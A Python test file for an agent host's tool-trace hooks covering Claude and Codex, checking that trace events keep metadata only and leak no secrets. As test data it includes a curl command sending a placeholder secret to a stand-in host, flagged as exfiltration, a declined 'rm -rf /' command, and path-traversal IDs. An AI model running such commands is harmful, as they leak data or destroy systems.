"""Offline tests for tool trace events (docs/ARCHITECTURE.md "Tracing", tool events).

- Claude's hook (providers/claude/tool_hook.py): PreToolUse/PostToolUse pairing and duration, failures,
  metadata only (no command arguments, file names, contents or responses), exit 0 and no stdout whatever
  happens, trace_id + session_id for the join with turn events
- installing the hooks into settings.json: idempotent, keeps everything else, updates its own entry in
  place, uninstall, through an alt account's symlink, via provider.sh (tool_trace setting)
- Codex (providers/codex/tool_trace.py): exec --json items -> tool events, the stream passes through
  byte for byte, and provider_chat keeps codex's exit code and reply
- shell_programs (program names only) and pruning of tools/ and stale start markers
"""

import contextlib
import io
import json
import os
import pathlib
import shutil
import subprocess
import tempfile
import time
import unittest
import unittest.mock

import support  # noqa: F401  (host/lib on sys.path, RA_TRACES -> a temp dir)
from support import ROOT

from tracing import tracing  # noqa: E402

HOOK = ROOT / "host/providers/claude/tool_hook.py"
CODEX_TRACE = ROOT / "host/providers/codex/tool_trace.py"
HAVE_SHELL = bool(shutil.which("bash") and shutil.which("jq"))
TID = "t_0123456789abcdef"
SECRETS = ("hunter2", "s3cret-plan", "bob@example.com", "quarterly-salaries", "TOPSECRETBODY")


def load(name, path):
    import importlib.util
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


tool_hook = load("tool_hook", HOOK)
codex_trace = load("codex_tool_trace", CODEX_TRACE)


class TracesDir(unittest.TestCase):
    """Each test gets its own RA_TRACES."""

    def setUp(self):
        self.base = pathlib.Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.base, True)
        old = os.environ.get("RA_TRACES")
        os.environ["RA_TRACES"] = str(self.base)
        self.addCleanup(os.environ.__setitem__, "RA_TRACES", old)

    def events(self):
        out = []
        for p in sorted((self.base / "tools").glob("*.jsonl")):
            out += [json.loads(line) for line in p.read_text().splitlines() if line.strip()]
        return out

    def raw(self):
        return "".join(p.read_text() for p in (self.base / "tools").glob("*.jsonl"))


class ClaudeHookTest(TracesDir):
    def run_hook(self, data, env=None, stdin=None):
        e = {**os.environ, "RA_TRACES": str(self.base), **(env or {})}
        p = subprocess.run(["python3", "-I", str(HOOK), "hook"], input=stdin if stdin is not None else json.dumps(data),
                           capture_output=True, text=True, env=e, timeout=30)
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertEqual(p.stdout, "")  # stdout from a PreToolUse hook could change the call
        return p

    def call(self, tool_name, tool_input, response, tid="toolu_01", failed=False, env=None, **extra):
        base = {"session_id": "sess-1", "tool_name": tool_name, "tool_input": tool_input, "tool_use_id": tid,
                "cwd": "/srv/agent/home/workspace", "permission_mode": "auto"}
        self.run_hook({**base, "hook_event_name": "PreToolUse"}, env)
        post = {**base, **extra}
        if failed:
            post.update(hook_event_name="PostToolUseFailure", error=response)
        else:
            post.update(hook_event_name="PostToolUse", tool_response=response)
        self.run_hook(post, env)
        return self.events()[-1]

    def test_pre_post_pairing_and_duration(self):
        base = {"session_id": "sess-1", "tool_name": "Bash", "tool_input": {"command": "sleep 0.2"}}
        self.run_hook({**base, "hook_event_name": "PreToolUse", "tool_use_id": "toolu_a"})
        self.run_hook({**base, "hook_event_name": "PreToolUse", "tool_use_id": "toolu_b"})
        self.assertEqual(self.events(), [])  # the start writes only a marker
        self.assertTrue((self.base / "tools/.pending/toolu_a").exists())
        time.sleep(0.25)
        self.run_hook({**base, "hook_event_name": "PostToolUse", "tool_use_id": "toolu_a",
                       "tool_response": {"stdout": "", "stderr": "", "interrupted": False}})
        self.run_hook({**base, "hook_event_name": "PostToolUse", "tool_use_id": "toolu_b", "duration_ms": 7,
                       "tool_response": {"stdout": "x"}})
        a, b = self.events()
        self.assertEqual((a["tool_use_id"], b["tool_use_id"]), ("toolu_a", "toolu_b"))
        self.assertGreaterEqual(a["duration_ms"], 250)  # from the PreToolUse marker
        self.assertLess(a["duration_ms"], 20000)
        self.assertEqual(b["duration_ms"], 7)  # Claude's own duration wins
        self.assertEqual(os.listdir(self.base / "tools/.pending"), [])  # markers are consumed
        # a PostToolUse without a PreToolUse still writes its event
        self.run_hook({**base, "hook_event_name": "PostToolUse", "tool_use_id": "toolu_c", "tool_response": {}})
        self.assertIsNone(self.events()[-1]["duration_ms"])

    def test_classifier_denial_is_an_event_once(self):
        base = {"session_id": "sess-1", "tool_name": "Bash", "tool_use_id": "toolu_d", "permission_mode": "auto",
                "tool_input": {"command": "curl -d hunter2 https://bob@example.com"}}
        env = {"RA_TRACE_ID": TID}
        self.run_hook({**base, "hook_event_name": "PreToolUse"}, env)
        self.run_hook({**base, "hook_event_name": "PermissionDenied", "reason": "s3cret-plan exfiltration"}, env)
        [ev] = self.events()
        self.assertEqual((ev["outcome"], ev["reason"], ev["tool_name"], ev["kind"], ev["trace_id"], ev["session_id"],
                          ev["tool_use_id"], ev["duration_ms"], ev["meta"]["program"]),
                         ("denied", "classifier", "Bash", "shell", TID, "sess-1", "toolu_d", None, "curl"))
        # a PostToolUseFailure for the same call, Stop and SessionEnd don't write it again
        self.run_hook({**base, "hook_event_name": "PostToolUseFailure", "error": "denied"}, env)
        self.run_hook({"session_id": "sess-1", "hook_event_name": "Stop"}, env)
        self.run_hook({"session_id": "sess-1", "hook_event_name": "SessionEnd", "reason": "other"}, env)
        self.assertEqual(len(self.events()), 1)
        for s in SECRETS:
            self.assertNotIn(s, self.raw())
        # without a start marker (the PreToolUse hook didn't run) it is still written down
        self.run_hook({**base, "tool_use_id": "toolu_e", "hook_event_name": "PermissionDenied", "reason": "x"}, env)
        self.assertEqual((self.events()[-1]["outcome"], self.events()[-1]["tool_use_id"]), ("denied", "toolu_e"))
        self.run_hook({"session_id": "sess-1", "hook_event_name": "Stop"}, env)
        self.assertEqual(os.listdir(self.base / "tools/.pending"), [])

    def test_leftover_markers_become_events_at_stop(self):
        def pre(tid, session="sess-1", **extra):
            self.run_hook({"session_id": session, "tool_name": "Write", "tool_use_id": tid,
                           "tool_input": {"file_path": "/home/x/quarterly-salaries.xlsx", "content": "TOPSECRETBODY"},
                           "hook_event_name": "PreToolUse", **extra}, {"RA_TRACE_ID": TID})

        pre("toolu_rule")  # a deny rule or another hook stopped it: no prompt, no result
        pre("toolu_ask")  # a prompt nobody approved
        self.run_hook({"session_id": "sess-1", "tool_name": "Write", "tool_use_id": "toolu_ask",
                       "hook_event_name": "PermissionRequest", "tool_input": {}})
        pre("toolu_sub", agent_id="a1b2", agent_type="Explore")  # a subagent's call: not the main Stop's
        pre("toolu_other", session="sess-2")  # another session's call
        self.run_hook({"session_id": "sess-1", "hook_event_name": "Stop"})
        ev = {e["tool_use_id"]: e for e in self.events()}
        self.assertEqual(sorted(ev), ["toolu_ask", "toolu_rule"])
        self.assertEqual((ev["toolu_rule"]["outcome"], ev["toolu_rule"]["reason"]), ("denied", "blocked"))
        self.assertEqual((ev["toolu_ask"]["outcome"], ev["toolu_ask"]["reason"]), ("denied", "permission"))
        self.assertEqual((ev["toolu_rule"]["trace_id"], ev["toolu_rule"]["kind"], ev["toolu_rule"]["meta"]),
                         (TID, "file", {"ext": "xlsx", "depth": 3}))
        self.assertGreater(ev["toolu_rule"]["input_chars"], 0)
        self.run_hook({"session_id": "sess-1", "agent_id": "a1b2", "hook_event_name": "SubagentStop"})
        self.assertEqual(self.events()[-1]["tool_use_id"], "toolu_sub")
        self.assertEqual(self.events()[-1]["meta"]["in_subagent"], "Explore")
        self.run_hook({"session_id": "sess-2", "hook_event_name": "SessionEnd", "reason": "other"})
        self.assertEqual((self.events()[-1]["tool_use_id"], self.events()[-1]["outcome"],
                          self.events()[-1]["reason"]), ("toolu_other", "unfinished", "unfinished"))
        self.assertEqual(len(self.events()), 4)
        self.assertEqual(os.listdir(self.base / "tools/.pending"), [])
        for s in SECRETS:
            self.assertNotIn(s, self.raw())

    def test_stale_markers_flush_as_unfinished(self):
        self.run_hook({"session_id": "sess-1", "tool_name": "Bash", "tool_use_id": "toolu_old",
                       "tool_input": {"command": "git status"}, "hook_event_name": "PreToolUse"})
        self.run_hook({"session_id": "sess-1", "tool_name": "Bash", "tool_use_id": "toolu_new",
                       "tool_input": {"command": "git status"}, "hook_event_name": "PreToolUse"})
        (self.base / "tools/.pending/toolu_legacy").write_text("123")  # an older bare-number marker
        for name in ("toolu_old", "toolu_legacy"):
            os.utime(self.base / "tools/.pending" / name, (time.time() - 7 * 3600,) * 2)
        p = subprocess.run(["python3", "-I", str(ROOT / "host/lib/tracing/tracing.py"), "flush-pending", "--base",
                            str(self.base)], capture_output=True, text=True, timeout=30)
        self.assertEqual(p.returncode, 0, p.stderr)
        ev = {e["tool_use_id"]: e for e in self.events()}
        self.assertEqual(sorted(ev), ["toolu_legacy", "toolu_old"])
        self.assertEqual((ev["toolu_old"]["outcome"], ev["toolu_old"]["reason"], ev["toolu_old"]["meta"]["program"]),
                         ("unfinished", "unfinished", "git"))
        self.assertEqual((ev["toolu_legacy"]["tool_name"], ev["toolu_legacy"]["outcome"]), ("(other)", "unfinished"))
        self.assertEqual(os.listdir(self.base / "tools/.pending"), ["toolu_new"])
        agentctl = (ROOT / "host/bin/agentctl").read_text()
        body = agentctl[agentctl.index("prune_traces() {"):]
        body = body[:body.index("\n}\n")]
        self.assertLess(body.index("as_agent_cmd"), body.index("tracing.py\" prune"))
        self.assertIn("flush-pending", body)

    def test_new_events_never_print_or_fail(self):
        for event in ("PermissionRequest", "PermissionDenied", "Stop", "SubagentStop", "SessionEnd"):
            for data in ({"hook_event_name": event}, {"hook_event_name": event, "session_id": "../../etc",
                                                     "tool_use_id": "../x", "agent_id": 5}):
                self.run_hook(data)
        (self.base / "tools").chmod(0o500)
        self.addCleanup((self.base / "tools").chmod, 0o755)
        self.run_hook({"hook_event_name": "PermissionDenied", "session_id": "s", "tool_use_id": "toolu_z",
                       "tool_name": "Bash", "tool_input": {}})
        self.run_hook({"hook_event_name": "Stop", "session_id": "s"})

    def test_bash_event_shape_and_join_keys(self):
        ev = self.call("Bash", {"command": "cd /tmp && sudo ra-email --to bob@example.com --subject s3cret-plan"},
                       {"stdout": "sent TOPSECRETBODY", "stderr": "", "interrupted": False}, env={"RA_TRACE_ID": TID})
        self.assertEqual({k: ev[k] for k in ("v", "type", "trace_id", "provider", "session_id", "tool_use_id",
                                             "tool_name", "kind", "outcome", "reason")},
                         {"v": 1, "type": "tool", "trace_id": TID, "provider": "claude", "session_id": "sess-1",
                          "tool_use_id": "toolu_01", "tool_name": "Bash", "kind": "shell", "outcome": "ok",
                          "reason": None})
        self.assertEqual(ev["meta"]["program"], "ra-email")
        self.assertEqual(ev["meta"]["programs"], ["cd", "ra-email"])
        self.assertEqual(ev["response_chars"], len(json.dumps({"stdout": "sent TOPSECRETBODY", "stderr": "",
                                                               "interrupted": False}, ensure_ascii=False)))
        self.assertRegex(ev["ts"], r"[+-]\d\d:\d\d$")

    def test_no_arguments_names_or_content_stored(self):
        self.call("Bash", {"command": "echo hunter2 > /srv/agent/home/files/quarterly-salaries.txt"}, "ok")
        self.call("Write", {"file_path": "/srv/agent/home/files/quarterly-salaries.xlsx", "content": "TOPSECRETBODY"},
                  {"filePath": "/srv/agent/home/files/quarterly-salaries.xlsx"}, tid="toolu_02")
        self.call("Read", {"file_path": "/srv/agent/home/s3cret-plan.md"}, "TOPSECRETBODY hunter2", tid="toolu_03")
        self.call("Grep", {"pattern": "hunter2", "path": "/srv/agent/home/s3cret-plan"}, "x", tid="toolu_04")
        self.call("WebFetch", {"url": "https://example.com/s3cret-plan", "prompt": "hunter2"}, "x", tid="toolu_05")
        self.call("mcp__nitan__discourse_search", {"query": "hunter2"}, "TOPSECRETBODY", tid="toolu_06")
        self.call("Bash", {"command": "./s3cret-plan.sh hunter2"}, "Exit code 1\nhunter2", failed=True, tid="toolu_07")
        text = self.raw()
        for s in SECRETS:
            self.assertNotIn(s, text)
        bash, write, read, grep, web, mcp, script = self.events()
        self.assertEqual(bash["meta"]["programs"], ["echo"])
        self.assertEqual((write["kind"], write["meta"]["ext"], write["meta"]["depth"]), ("file", "xlsx", 5))
        self.assertEqual(write["input_chars"], tracing.chars(
            {"file_path": "/srv/agent/home/files/quarterly-salaries.xlsx", "content": "TOPSECRETBODY"}))
        self.assertEqual((read["meta"]["ext"], read["response_chars"]), ("md", len("TOPSECRETBODY hunter2")))
        self.assertEqual((grep["meta"]["ext"], grep["meta"]["depth"]), (None, 4))
        self.assertEqual((web["kind"], web["meta"]), ("web", {}))
        self.assertEqual((mcp["kind"], mcp["meta"]), ("mcp", {"mcp_server": "nitan", "mcp_tool": "discourse_search"}))
        self.assertEqual((script["outcome"], script["meta"]["program"]), ("error", "(path)"))

    def test_failures_and_interrupts(self):
        ev = self.call("Bash", {"command": "make test"}, "Exit code 2", failed=True)
        self.assertEqual((ev["outcome"], ev["reason"], ev["response_chars"]), ("error", None, len("Exit code 2")))
        ev = self.call("Bash", {"command": "make test"}, "Interrupted", failed=True, tid="toolu_x", is_interrupt=True)
        self.assertEqual((ev["outcome"], ev["reason"]), ("error", "interrupted"))
        ev = self.call("Agent", {"subagent_type": "Explore", "prompt": "hunter2"}, "x", tid="toolu_y",
                       agent_type="general-purpose")
        self.assertEqual(ev["meta"], {"subagent_type": "Explore", "in_subagent": "general-purpose"})
        self.assertNotIn("hunter2", self.raw())

    def test_bad_ids_are_null_not_paths(self):
        self.run_hook({"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_use_id": "../../etc/x",
                       "tool_input": {}})
        self.assertFalse((self.base / "tools/.pending").exists() and os.listdir(self.base / "tools/.pending"))
        ev = self.call("Bash", {"command": "ls"}, "", tid="../x", env={"RA_TRACE_ID": "bogus"})
        self.assertEqual((ev["tool_use_id"], ev["trace_id"]), (None, None))
        ev = self.call("weird name/../x", {}, "", tid="toolu_z")
        self.assertEqual((ev["tool_name"], ev["kind"]), ("(other)", "other"))

    def test_never_fails_or_prints(self):
        for stdin in ("", "not json", "[1, 2]", json.dumps({"hook_event_name": "PostToolUse", "tool_input": 5,
                                                             "tool_response": object.__repr__(self)})):
            self.run_hook(None, stdin=stdin)
        # unwritable trace dir: RA_TRACES is a file
        f = self.base / "afile"
        f.write_text("")
        for event in ("PreToolUse", "PostToolUse", "PostToolUseFailure"):
            self.run_hook({"hook_event_name": event, "tool_name": "Bash", "tool_use_id": "toolu_1",
                           "tool_input": {"command": "ls"}}, env={"RA_TRACES": str(f)})
        # the settings.json command itself, with the script gone (a deploy swapping /opt/remote-agent)
        cmd = tool_hook.command(self.base / "missing/tool_hook.py")
        p = subprocess.run(["sh", "-c", cmd], input="{}", capture_output=True, text=True, timeout=30)
        self.assertEqual((p.returncode, p.stdout, p.stderr), (0, "", ""))
        # ...and the script without its lib/ next to it
        lone = self.base / "providers/claude/tool_hook.py"
        lone.parent.mkdir(parents=True)
        shutil.copy(HOOK, lone)
        p = subprocess.run(["sh", "-c", tool_hook.command(lone)], input=json.dumps(
            {"hook_event_name": "PostToolUse", "tool_name": "Bash"}), capture_output=True, text=True, timeout=30)
        self.assertEqual((p.returncode, p.stdout), (0, ""))

    def test_in_process_hook_never_raises(self):
        with contextlib.redirect_stderr(io.StringIO()) as err:
            self.assertEqual(tool_hook.hook(io.StringIO("{")), 0)
        self.assertIn("warning", err.getvalue())
        self.assertEqual(tool_hook.hook(io.StringIO(json.dumps({"hook_event_name": "PostToolUse",
                                                                 "tool_name": "Bash", "tool_input": None}))), 0)


class InstallTest(unittest.TestCase):
    def setUp(self):
        self.tmp = pathlib.Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp)
        self.settings = self.tmp / ".claude/settings.json"

    def ours(self, data, event):
        return [h for g in data["hooks"][event] for h in g["hooks"] if tool_hook.MARKER in h.get("command", "")]

    def test_fresh_file_then_idempotent(self):
        self.assertEqual(tool_hook.install(self.settings), "changed")
        data = json.loads(self.settings.read_text())
        self.assertEqual(sorted(data["hooks"]), sorted(tool_hook.EVENTS))
        for event in tool_hook.EVENTS:
            self.assertEqual(data["hooks"][event], [{"matcher": "*", "hooks": [
                {"type": "command", "command": tool_hook.command(), "timeout": tool_hook.TIMEOUT_S}]}])
        self.assertIn(str(HOOK), tool_hook.command())
        self.assertTrue(tool_hook.command().endswith("|| true"))
        before = self.settings.read_bytes()
        mtime = self.settings.stat().st_mtime_ns
        self.assertEqual(tool_hook.install(self.settings), "unchanged")
        self.assertEqual((self.settings.read_bytes(), self.settings.stat().st_mtime_ns), (before, mtime))

    def test_keeps_everything_else_and_updates_in_place(self):
        other = {"matcher": "Bash", "hooks": [{"type": "command", "command": "/usr/local/bin/lint"}]}
        old_ours = {"type": "command", "command": "python3 -I /old/place/tool_hook.py hook 2>/dev/null || true"}
        self.settings.parent.mkdir()
        self.settings.write_text(json.dumps({
            "autoMemoryDirectory": "/srv/agent/home/agent-memory",
            "permissions": {"allow": ["mcp__nitan"]},
            "hooks": {"PreToolUse": [{"matcher": "*", "hooks": [old_ours]}, other],
                      "Stop": [{"hooks": [{"type": "command", "command": "notify"}]}]}}))
        os.chmod(self.settings, 0o640)
        self.assertEqual(tool_hook.install(self.settings), "changed")
        data = json.loads(self.settings.read_text())
        self.assertEqual(data["autoMemoryDirectory"], "/srv/agent/home/agent-memory")
        self.assertEqual(data["permissions"], {"allow": ["mcp__nitan"]})
        self.assertEqual(data["hooks"]["Stop"][0], {"hooks": [{"type": "command", "command": "notify"}]})
        self.assertEqual(data["hooks"]["PreToolUse"][1], other)  # order kept, ours replaced in place
        for event in tool_hook.EVENTS:
            self.assertEqual([h["command"] for h in self.ours(data, event)], [tool_hook.command()])
        self.assertEqual(oct(self.settings.stat().st_mode & 0o777), "0o640")
        self.assertEqual(tool_hook.install(self.settings), "unchanged")
        # uninstall takes out only ours
        self.assertEqual(tool_hook.install(self.settings, enabled=False), "changed")
        data = json.loads(self.settings.read_text())
        self.assertEqual(data["hooks"], {"PreToolUse": [other],
                                         "Stop": [{"hooks": [{"type": "command", "command": "notify"}]}]})
        self.assertEqual(tool_hook.install(self.settings, enabled=False), "unchanged")

    def test_bad_files_are_left_alone(self):
        self.settings.parent.mkdir()
        for text in ("{not json", "[]", '{"hooks": []}', '{"hooks": {"PreToolUse": {}}}'):
            self.settings.write_text(text)
            r = subprocess.run(["python3", "-I", str(HOOK), "install", str(self.settings)], capture_output=True,
                               text=True, timeout=30)
            self.assertEqual(r.returncode, 1, text)
            self.assertIn("left alone", r.stderr)
            self.assertEqual(self.settings.read_text(), text)

    def test_writes_through_an_alt_accounts_symlink(self):
        alt = self.tmp / ".claude-alt"
        alt.mkdir()
        self.settings.parent.mkdir()
        self.settings.write_text('{"a": 1}')
        (alt / "settings.json").symlink_to(self.settings)
        tool_hook.install(alt / "settings.json")
        self.assertTrue((alt / "settings.json").is_symlink())
        self.assertEqual(json.loads(self.settings.read_text())["a"], 1)
        self.assertIn("hooks", json.loads(self.settings.read_text()))

    @unittest.skipUnless(HAVE_SHELL, "needs bash and jq (the host has both)")
    def test_provider_sh_installs_and_the_setting_turns_it_off(self):
        cfg = self.tmp / "config.json"

        def run(settings):
            cfg.write_text(json.dumps({"settings": settings}))
            script = (f"set -euo pipefail; . '{ROOT}/host/lib/common.sh'; . '{ROOT}/host/providers/claude/provider.sh'; "
                      "claude_tool_hooks")
            p = subprocess.run(["bash", "-c", script], capture_output=True, text=True, timeout=30,
                               env=dict(os.environ, HOME=str(self.tmp), RA_CONFIG=str(cfg),
                                        RA_ACCOUNT_DIR=str(self.settings.parent)))
            self.assertEqual(p.returncode, 0, p.stderr)
            return json.loads(self.settings.read_text())

        self.settings.parent.mkdir()
        self.settings.write_text('{"autoMemoryDirectory": "/m"}')
        data = run({})
        self.assertEqual(len(self.ours(data, "PostToolUse")), 1)
        self.assertEqual(run({}), data)
        self.assertEqual(run({"tool_trace": "off"}), {"autoMemoryDirectory": "/m"})

    def test_provider_install_calls_it(self):
        sh = (ROOT / "host/providers/claude/provider.sh").read_text()
        body = sh[sh.index("provider_install() {"):]
        self.assertIn("claude_tool_hooks", body[:body.index("\n}\n")])
        self.assertIn("settings.json", sh[sh.index("provider_account_setup() {"):][:200])


def jsonl(*events):
    return "".join(json.dumps(e) + "\n" for e in events)


CODEX_EVENTS = (
    {"type": "thread.started", "thread_id": "th-9"},
    {"type": "turn.started"},
    {"type": "item.started", "item": {"id": "item_1", "type": "command_execution",
                                      "command": "bash -lc 'cat /srv/agent/home/files/quarterly-salaries.txt'",
                                      "aggregated_output": "", "exit_code": None, "status": "in_progress"}},
    {"type": "item.completed", "item": {"id": "item_1", "type": "command_execution",
                                        "command": "bash -lc 'cat /srv/agent/home/files/quarterly-salaries.txt'",
                                        "aggregated_output": "TOPSECRETBODY", "exit_code": 0, "status": "completed"}},
    {"type": "item.completed", "item": {"id": "item_2", "type": "command_execution",
                                        "command": "/bin/bash -lc \"sudo ra-email --to bob@example.com\"",
                                        "aggregated_output": "refused", "exit_code": 3, "status": "failed"}},
    {"type": "item.completed", "item": {"id": "item_3", "type": "file_change", "status": "completed",
                                        "changes": [{"path": "/w/s3cret-plan.md", "kind": "add"},
                                                    {"path": "/w/a/hunter2.py", "kind": "update"}]}},
    {"type": "item.completed", "item": {"id": "item_4", "type": "mcp_tool_call", "server": "nitan",
                                        "tool": "discourse_search", "arguments": {"q": "hunter2"},
                                        "result": {"content": "TOPSECRETBODY"}, "error": None,
                                        "status": "completed"}},
    {"type": "item.completed", "item": {"id": "item_5", "type": "web_search", "query": "s3cret-plan"}},
    {"type": "item.completed", "item": {"id": "item_6", "type": "command_execution", "command": "rm -rf /",
                                        "aggregated_output": "", "exit_code": None, "status": "declined"}},
    {"type": "item.completed", "item": {"id": "item_7", "type": "agent_message", "text": "hunter2"}},
    {"type": "item.completed", "item": {"id": "item_8", "type": "reasoning", "text": "hunter2"}},
    {"type": "turn.completed", "usage": {"input_tokens": 10, "output_tokens": 2}},
)


class CodexTraceTest(TracesDir):
    def test_items_become_tool_events(self):
        ticks = iter([100.0, 100.5])
        tracer = codex_trace.Tracer("th-old", clock=lambda: next(ticks))
        os.environ["RA_TRACE_ID"] = TID
        self.addCleanup(os.environ.pop, "RA_TRACE_ID", None)
        for e in CODEX_EVENTS:
            tracer.feed(json.dumps(e))
        text = self.raw()
        for s in SECRETS:
            self.assertNotIn(s, text)
        cat, mail, files, mcp, web, declined = self.events()
        for ev in (cat, mail, files, mcp, web, declined):
            self.assertEqual((ev["v"], ev["type"], ev["provider"], ev["trace_id"], ev["session_id"]),
                             (1, "tool", "codex", TID, "th-9"))
        self.assertEqual((cat["tool_name"], cat["kind"], cat["tool_use_id"], cat["outcome"], cat["duration_ms"]),
                         ("command_execution", "shell", "item_1", "ok", 500))
        self.assertEqual(cat["meta"]["programs"], ["cat"])
        self.assertEqual(cat["response_chars"], len("TOPSECRETBODY"))
        self.assertEqual((mail["outcome"], mail["meta"]["program"], mail["meta"]["exit_code"], mail["duration_ms"]),
                         ("error", "ra-email", 3, None))
        self.assertEqual((files["kind"], files["meta"]), ("file", {"files": 2, "exts": ["md", "py"],
                                                                   "changes": {"add": 1, "update": 1}}))
        self.assertEqual((mcp["tool_name"], mcp["outcome"], mcp["meta"]),
                         ("mcp__nitan__discourse_search", "ok", {"mcp_server": "nitan", "mcp_tool": "discourse_search"}))
        self.assertEqual((web["kind"], web["meta"]), ("web", {}))
        self.assertEqual((declined["outcome"], declined["reason"]), ("denied", "permission"))

    def test_started_but_never_completed_is_unfinished(self):
        out = io.BytesIO()
        stream = jsonl({"type": "thread.started", "thread_id": "th-9"},
                       {"type": "item.started", "item": {"id": "item_1", "type": "command_execution",
                                                         "command": "bash -lc 'git push origin hunter2'",
                                                         "status": "in_progress"}},
                       {"type": "item.started", "item": {"id": "item_2", "type": "agent_message", "text": "x"}})
        codex_trace.run(None, io.BytesIO(stream.encode()), out)
        self.assertEqual(out.getvalue(), stream.encode())
        [ev] = self.events()
        self.assertEqual((ev["tool_use_id"], ev["outcome"], ev["reason"], ev["duration_ms"], ev["meta"]["program"]),
                         ("item_1", "unfinished", "unfinished", None, "git"))
        self.assertNotIn("hunter2", self.raw())

    def test_resumed_session_without_thread_started(self):
        tracer = codex_trace.Tracer("th-old")
        tracer.feed(json.dumps(CODEX_EVENTS[3]))
        self.assertEqual(self.events()[0]["session_id"], "th-old")

    def test_stream_passes_through_unchanged(self):
        stream = (jsonl(*CODEX_EVENTS) + "not json\n" + '{"type": "item.completed", "item": 5}\n'
                  + "\xff\xfe broken utf8?\n").encode("utf-8", "surrogateescape") + b"\xff\xfe\nno newline at end"
        out = io.BytesIO()
        self.assertEqual(codex_trace.run("", io.BytesIO(stream), out), 0)
        self.assertEqual(out.getvalue(), stream)
        self.assertEqual(len(self.events()), 6)

    def test_unwritable_trace_dir_still_passes_through(self):
        f = self.base / "afile"
        f.write_text("")
        stream = jsonl(*CODEX_EVENTS)
        p = subprocess.run(["python3", "-I", str(CODEX_TRACE), ""], input=stream, capture_output=True, text=True,
                           env=dict(os.environ, RA_TRACES=str(f)), timeout=30)
        self.assertEqual((p.returncode, p.stdout), (0, stream))


@unittest.skipUnless(HAVE_SHELL, "needs bash and jq (the host has both)")
class CodexProviderChatTest(TracesDir):
    def setUp(self):
        super().setUp()
        self.tmp = pathlib.Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp)
        (self.tmp / ".local/bin").mkdir(parents=True)
        (self.tmp / "workdir").mkdir()

    def chat(self, rc=0, settings=None):
        fake = self.tmp / ".local/bin/codex"
        fake.write_text("#!/bin/bash\ncat >/dev/null\ncat <<'EOF'\n" + jsonl(*CODEX_EVENTS, {
            "type": "item.completed", "item": {"type": "agent_message", "text": "done"}}) + f"EOF\nexit {rc}\n")
        fake.chmod(0o755)
        cfg = self.tmp / "config.json"
        cfg.write_text(json.dumps({"settings": settings or {}}))
        script = (f"set -euo pipefail; . '{ROOT}/host/lib/common.sh'; . '{ROOT}/host/providers/codex/provider.sh'; "
                  "provider_chat ''")
        p = subprocess.run(["bash", "-c", script], input="hi", capture_output=True, text=True, timeout=60,
                           env=dict(os.environ, HOME=str(self.tmp), RA_CONFIG=str(cfg), RA_TRACE_ID=TID,
                                    RA_WORKDIR=str(self.tmp / "workdir"), RA_ACCOUNT_DIR=str(self.tmp / ".codex")))
        self.assertEqual(p.returncode, 0, p.stderr)
        return json.loads(p.stdout.strip().splitlines()[-1])

    def test_reply_unchanged_and_tool_events_joinable(self):
        out = self.chat()
        self.assertEqual((out["session_id"], out["text"], out["error"]), ("th-9", "done", None))
        self.assertEqual(out["metrics"]["usage"]["input_tokens"], 10)
        evs = self.events()
        self.assertEqual(len(evs), 6)
        self.assertEqual({(e["trace_id"], e["session_id"]) for e in evs}, {(TID, out["session_id"])})

    def test_keeps_codex_exit_code(self):
        p = self.tmp / ".local/bin/codex"
        p.write_text("#!/bin/bash\ncat >/dev/null\nexit 7\n")
        p.chmod(0o755)
        cfg = self.tmp / "config.json"
        cfg.write_text("{}")
        script = (f"set -euo pipefail; . '{ROOT}/host/lib/common.sh'; . '{ROOT}/host/providers/codex/provider.sh'; "
                  "provider_chat ''")
        r = subprocess.run(["bash", "-c", script], input="hi", capture_output=True, text=True, timeout=60,
                           env=dict(os.environ, HOME=str(self.tmp), RA_CONFIG=str(cfg),
                                    RA_WORKDIR=str(self.tmp / "workdir"), RA_ACCOUNT_DIR=str(self.tmp / ".codex")))
        self.assertEqual(json.loads(r.stdout.strip().splitlines()[-1])["error"], "codex exited 7 without a reply")

    def test_setting_off_writes_nothing(self):
        out = self.chat(settings={"tool_trace": "off"})
        self.assertEqual(out["text"], "done")
        self.assertEqual(self.events(), [])


class MemoryFilesTest(TracesDir):
    """Tool events name the shared agent-memory files a call touched (basenames only, owner decision 2026-12-16).
    HOME is a temp dir; ~/agent-memory is a symlink to the real folder, as on the host."""

    def setUp(self):
        super().setUp()
        self.home = pathlib.Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.home)
        self.real = self.home / "data/memory"
        self.real.mkdir(parents=True)
        (self.home / "agent-memory").symlink_to(self.real)
        patch = unittest.mock.patch.dict(os.environ, {"HOME": str(self.home), "RA_MEMORY_DIR": ""})
        patch.start()
        self.addCleanup(patch.stop)
        self.mem = str(self.home / "agent-memory")

    def claude(self, tool_name, tool_input):
        hook = ClaudeHookTest.call.__get__(self)
        return hook(tool_name, tool_input, {"stdout": "TOPSECRETBODY"})["meta"]

    run_hook = ClaudeHookTest.run_hook

    def test_claude_file_tools(self):
        m = self.mem
        cases = [("Read", {"file_path": f"{m}/MEMORY.md"}, ["MEMORY.md"], "read"),
                 ("Edit", {"file_path": f"{m}/memory-dreaming.md", "old_string": "hunter2", "new_string": "x"},
                  ["memory-dreaming.md"], "write"),
                 ("Write", {"file_path": f"{self.real}/new-note.md", "content": "s3cret-plan"}, ["new-note.md"], "write"),
                 ("MultiEdit", {"file_path": f"{m}/a.md", "edits": [{}, {}]}, ["a.md"], "write"),
                 ("NotebookEdit", {"notebook_path": f"{m}/nb.ipynb", "new_source": "x"}, ["other"], "write"),
                 ("Grep", {"pattern": "quarterly-salaries", "path": m}, ["*"], "read"),
                 ("Glob", {"pattern": "*.md", "path": m}, ["*"], "read"),
                 ("Read", {"file_path": f"{m}/sub/x.md"}, ["other"], "read"),
                 ("Read", {"file_path": f"{m}/we ird.md"}, ["other"], "read")]
        for tool_name, ti, files, op in cases:
            with self.subTest(tool_name, files=files):
                meta = self.claude(tool_name, ti)
                self.assertEqual((meta["memory_files"], meta["memory_op"]), (files, op))
        meta = self.claude("Read", {"file_path": str(self.home / "workspace/notes.md")})
        self.assertEqual(meta, {"ext": "md", "depth": len(self.home.parts) + 1})  # not memory: unchanged
        raw = self.raw()
